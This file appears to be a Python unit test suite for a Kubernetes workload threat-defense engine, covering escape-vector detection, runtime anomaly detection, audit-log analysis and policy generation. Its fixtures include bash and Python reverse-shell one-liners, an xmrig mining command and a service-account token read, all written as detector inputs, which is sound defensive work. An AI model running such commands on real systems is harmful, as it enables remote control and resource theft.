"""
Unit Test Suite for Cloud Container & Kubernetes Workload Runtime Threat Defense.

Tests container escape vector detection, runtime process/network anomaly identification,
Kubernetes audit log analysis, and admission guardrail synthesis.
"""

import unittest
import yaml
from container_security.workload_defense_engine import (
    ThreatSeverity,
    EscapeVectorType,
    ProcessAnomalyType,
    ContainerEscapeDetector,
    RuntimeAnomalyDetector,
    KubernetesAuditAnalyzer,
    AdmissionGuardrailSynthesizer,
    WorkloadDefenseEngine,
)


class TestContainerWorkloadDefense(unittest.TestCase):

    def setUp(self):
        self.engine = WorkloadDefenseEngine()
        self.escape_detector = ContainerEscapeDetector()
        self.runtime_detector = RuntimeAnomalyDetector()
        self.audit_analyzer = KubernetesAuditAnalyzer()
        self.guardrail_synthesizer = AdmissionGuardrailSynthesizer()

    def test_privileged_container_escape_vector(self):
        """Verify detection of securityContext.privileged: true (MITRE T1611)."""
        manifest = {
            "apiVersion": "v1",
            "kind": "Pod",
            "metadata": {"name": "privileged-debugger", "namespace": "prod-app"},
            "spec": {
                "containers": [
                    {
                        "name": "debugger",
                        "image": "alpine:latest",
                        "securityContext": {
                            "privileged": True,
                        }
                    }
                ]
            }
        }
        profile = self.engine.assess_workload_specification(manifest)
        self.assertGreaterEqual(profile.risk_score, 30.0)
        self.assertEqual(profile.pod_security_standard, "Privileged")
        self.assertIn("PRIVILEGED_FLAG", profile.escape_vectors)

        crit_findings = [f for f in profile.findings if f.severity == ThreatSeverity.CRITICAL]
        self.assertTrue(any(f.mitre_attack_id == "T1611" for f in crit_findings))
        self.assertTrue(any("Privileged Container" in f.title for f in crit_findings))

    def test_host_root_and_socket_mount_vectors(self):
        """Verify detection of hostPath root '/' and docker socket mounts."""
        manifest = {
            "apiVersion": "apps/v1",
            "kind": "Deployment",
            "metadata": {"name": "daemon-collector", "namespace": "monitoring"},
            "spec": {
                "template": {
                    "spec": {
                        "volumes": [
                            {"name": "root-fs", "hostPath": {"path": "/"}},
                            {"name": "dockersock", "hostPath": {"path": "/var/run/docker.sock"}}
                        ],
                        "containers": [
                            {
                                "name": "collector",
                                "image": "collector:1.0",
                                "securityContext": {"allowPrivilegeEscalation": False}
                            }
                        ]
                    }
                }
            }
        }
        profile = self.engine.assess_workload_specification(manifest)
        self.assertIn("HOST_ROOT_MOUNT", profile.escape_vectors)
        self.assertIn("DOCKER_SOCKET_MOUNT", profile.escape_vectors)
        self.assertGreaterEqual(profile.risk_score, 60.0)
        self.assertEqual(profile.risk_level, "CRITICAL")

    def test_dangerous_capabilities(self):
        """Verify detection of CAP_SYS_ADMIN and high-risk Linux capabilities."""
        manifest = {
            "kind": "Pod",
            "metadata": {"name": "net-troubleshooter", "namespace": "default"},
            "spec": {
                "containers": [
                    {
                        "name": "troubleshooter",
                        "image": "nmap:latest",
                        "securityContext": {
                            "capabilities": {
                                "add": ["CAP_SYS_ADMIN", "CAP_SYS_PTRACE", "CAP_NET_ADMIN"]
                            }
                        }
                    }
                ]
            }
        }
        findings = self.escape_detector.detect_escape_vectors(manifest)
        crit_caps = [f for f in findings if f.severity == ThreatSeverity.CRITICAL and "CAP_SYS_ADMIN" in f.title]
        high_caps = [f for f in findings if f.severity == ThreatSeverity.HIGH and "CAP_NET_ADMIN" in f.title]
        self.assertTrue(len(crit_caps) >= 1)
        self.assertTrue(len(high_caps) >= 1)

    def test_host_namespaces_sharing(self):
        """Verify detection of hostPID, hostNetwork, and hostIPC namespace sharing."""
        manifest = {
            "kind": "Pod",
            "metadata": {"name": "host-spy", "namespace": "default"},
            "spec": {
                "hostPID": True,
                "hostNetwork": True,
                "hostIPC": True,
                "containers": [{"name": "spy", "image": "busybox"}]
            }
        }
        profile = self.engine.assess_workload_specification(manifest)
        self.assertIn("HOST_PID_NAMESPACE", profile.escape_vectors)
        self.assertIn("HOST_NETWORK_NAMESPACE", profile.escape_vectors)
        self.assertIn("HOST_IPC_NAMESPACE", profile.escape_vectors)
        self.assertGreaterEqual(profile.risk_score, 60.0)

    def test_benign_hardened_workload(self):
        """Verify that a fully hardened workload achieves Restricted PSS and zero escape vectors."""
        manifest = {
            "kind": "Pod",
            "metadata": {"name": "hardened-service", "namespace": "payments"},
            "spec": {
                "automountServiceAccountToken": False,
                "containers": [
                    {
                        "name": "web",
                        "image": "nginx:alpine",
                        "securityContext": {
                            "allowPrivilegeEscalation": False,
                            "readOnlyRootFilesystem": True,
                            "runAsNonRoot": True,
                            "runAsUser": 10001,
                            "capabilities": {
                                "drop": ["ALL"]
                            }
                        }
                    }
                ]
            }
        }
        profile = self.engine.assess_workload_specification(manifest)
        self.assertEqual(profile.risk_score, 0.0)
        self.assertEqual(profile.risk_level, "LOW")
        self.assertEqual(profile.pod_security_standard, "Restricted")
        self.assertEqual(len(profile.escape_vectors), 0)
        self.assertIn("NoPrivilegedContainers", profile.passed_checks)
        self.assertIn("NoHostRootMounts", profile.passed_checks)

    def test_runtime_reverse_shell_detection(self):
        """Verify detection of interactive reverse shell execution in container."""
        event_bash = {
            "event_type": "process",
            "cmdline": "bash -i >& /dev/tcp/198.51.100.23/4444 0>&1",
            "binary_path": "/bin/bash",
            "container_id": "c12948a",
            "pod_name": "checkout-svc-78df",
            "namespace": "production"
        }
        finding = self.runtime_detector.analyze_process_event(event_bash)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, ThreatSeverity.CRITICAL)
        self.assertEqual(finding.mitre_attack_id, "T1609")
        self.assertEqual(finding.metadata["anomaly_type"], ProcessAnomalyType.REVERSE_SHELL.value)

        event_python = {
            "event_type": "process",
            "cmdline": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"10.0.0.1\",1337));os.dup2(s.fileno(),0);subprocess.call([\"/bin/sh\",\"-i\"])'",
            "binary_path": "/usr/bin/python3",
            "container_id": "c98341b",
            "pod_name": "worker-pod",
            "namespace": "default"
        }
        finding_py = self.runtime_detector.analyze_process_event(event_python)
        self.assertIsNotNone(finding_py)
        self.assertEqual(finding_py.metadata["anomaly_type"], ProcessAnomalyType.REVERSE_SHELL.value)

    def test_runtime_cryptominer_detection(self):
        """Verify detection of mining binaries and mining pool connections."""
        event_miner = {
            "event_type": "process",
            "cmdline": "/tmp/xmrig --donate-level 1 -o stratum+tcp://xmr.pool.minergate.com:45700 -u 48edf... -p x",
            "binary_path": "/tmp/xmrig",
            "container_id": "c44910f",
            "pod_name": "auth-api-56",
            "namespace": "prod"
        }
        finding = self.runtime_detector.analyze_process_event(event_miner)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, ThreatSeverity.HIGH)
        self.assertEqual(finding.mitre_attack_id, "T1496")
        self.assertEqual(finding.metadata["anomaly_type"], ProcessAnomalyType.CRYPTOMINER.value)

    def test_runtime_volatile_directory_execution(self):
        """Verify detection of binary execution launched from /dev/shm."""
        event_shm = {
            "event_type": "process",
            "cmdline": "/dev/shm/kdevtmpfsi",
            "binary_path": "/dev/shm/kdevtmpfsi",
            "container_id": "c88219c",
            "pod_name": "redis-cache",
            "namespace": "database"
        }
        finding = self.runtime_detector.analyze_process_event(event_shm)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, ThreatSeverity.HIGH)
        self.assertEqual(finding.mitre_attack_id, "T1059")
        self.assertEqual(finding.metadata["anomaly_type"], ProcessAnomalyType.VOLATILE_EXECUTION.value)

    def test_runtime_sensitive_file_access(self):
        """Verify detection of ServiceAccount JWT token access by unauthorized process."""
        event_token = {
            "event_type": "file",
            "filepath": "/var/run/secrets/kubernetes.io/serviceaccount/token",
            "operation": "read",
            "process": "curl",
            "container_id": "c33100a",
            "pod_name": "frontend-web",
            "namespace": "default"
        }
        finding = self.runtime_detector.analyze_file_access_event(event_token)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, ThreatSeverity.HIGH)
        self.assertEqual(finding.mitre_attack_id, "T1552.007")

    def test_k8s_audit_cluster_admin_binding(self):
        """Verify detection of cluster-admin binding in Kubernetes audit logs."""
        audit_record = {
            "verb": "create",
            "stage": "ResponseComplete",
            "user": {
                "username": "attacker-compromised-sa",
                "groups": ["system:authenticated"]
            },
            "objectRef": {
                "resource": "clusterrolebindings",
                "name": "malicious-admin-escalation"
            },
            "requestObject": {
                "roleRef": {
                    "apiGroup": "rbac.authorization.k8s.io",
                    "kind": "ClusterRole",
                    "name": "cluster-admin"
                },
                "subjects": [
                    {"kind": "ServiceAccount", "name": "backdoor-sa", "namespace": "default"}
                ]
            }
        }
        finding = self.audit_analyzer.analyze_audit_record(audit_record)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, ThreatSeverity.CRITICAL)
        self.assertEqual(finding.mitre_attack_id, "T1098")
        self.assertIn("cluster-admin", finding.title.lower())

    def test_k8s_audit_bulk_secret_enumeration(self):
        """Verify detection of bulk secret listing by untrusted identity."""
        audit_record = {
            "verb": "list",
            "stage": "ResponseComplete",
            "user": {
                "username": "intern-analyst@corp.io",
                "groups": ["developers"]
            },
            "objectRef": {
                "resource": "secrets",
                "namespace": "finance-production"
            }
        }
        finding = self.audit_analyzer.analyze_audit_record(audit_record)
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, ThreatSeverity.HIGH)
        self.assertEqual(finding.mitre_attack_id, "T1552.007")

    def test_guardrail_synthesis_vap_opa_kyverno(self):
        """Verify automated generation of Kubernetes ValidatingAdmissionPolicy, OPA, and Kyverno."""
        # 1. ValidatingAdmissionPolicy
        vap_yaml = self.engine.synthesize_remediation_guardrails("validating_admission_policy")
        docs = list(yaml.safe_load_all(vap_yaml))
        self.assertEqual(len(docs), 2)
        self.assertEqual(docs[0]["kind"], "ValidatingAdmissionPolicy")
        self.assertEqual(docs[1]["kind"], "ValidatingAdmissionPolicyBinding")
        self.assertIn("spec", docs[0])

        # 2. OPA Gatekeeper
        opa_yaml = self.engine.synthesize_remediation_guardrails("opa_gatekeeper")
        opa_docs = list(yaml.safe_load_all(opa_yaml))
        self.assertEqual(len(opa_docs), 2)
        self.assertEqual(opa_docs[0]["kind"], "ConstraintTemplate")

        # 3. Kyverno
        kyverno_yaml = self.engine.synthesize_remediation_guardrails("kyverno")
        kyverno_doc = yaml.safe_load(kyverno_yaml)
        self.assertEqual(kyverno_doc["kind"], "ClusterPolicy")

    def test_executive_report_generation(self):
        """Verify compilation of end-to-end security posture report."""
        bad_manifest = {
            "kind": "Pod",
            "metadata": {"name": "vulnerable-app", "namespace": "stage"},
            "spec": {"hostPID": True, "containers": [{"name": "app", "image": "vulnerable"}]}
        }
        profile = self.engine.assess_workload_specification(bad_manifest)

        runtime_event = {
            "event_type": "process",
            "cmdline": "xmrig --url xmr.pool.com",
            "binary_path": "/tmp/xmrig",
            "container_id": "c1",
            "pod_name": "vulnerable-app",
            "namespace": "stage"
        }
        runtime_findings = self.engine.analyze_runtime_telemetry([runtime_event])

        report = self.engine.generate_security_posture_report([profile], runtime_findings, [])
        self.assertEqual(report["summary"]["workloads_assessed"], 1)
        self.assertEqual(report["summary"]["runtime_events_evaluated"], 1)
        self.assertGreaterEqual(report["summary"]["total_findings"], 2)
        self.assertIn("T1611", report["mitre_matrix"])
        self.assertIn("T1496", report["mitre_matrix"])


if __name__ == "__main__":
    unittest.main()
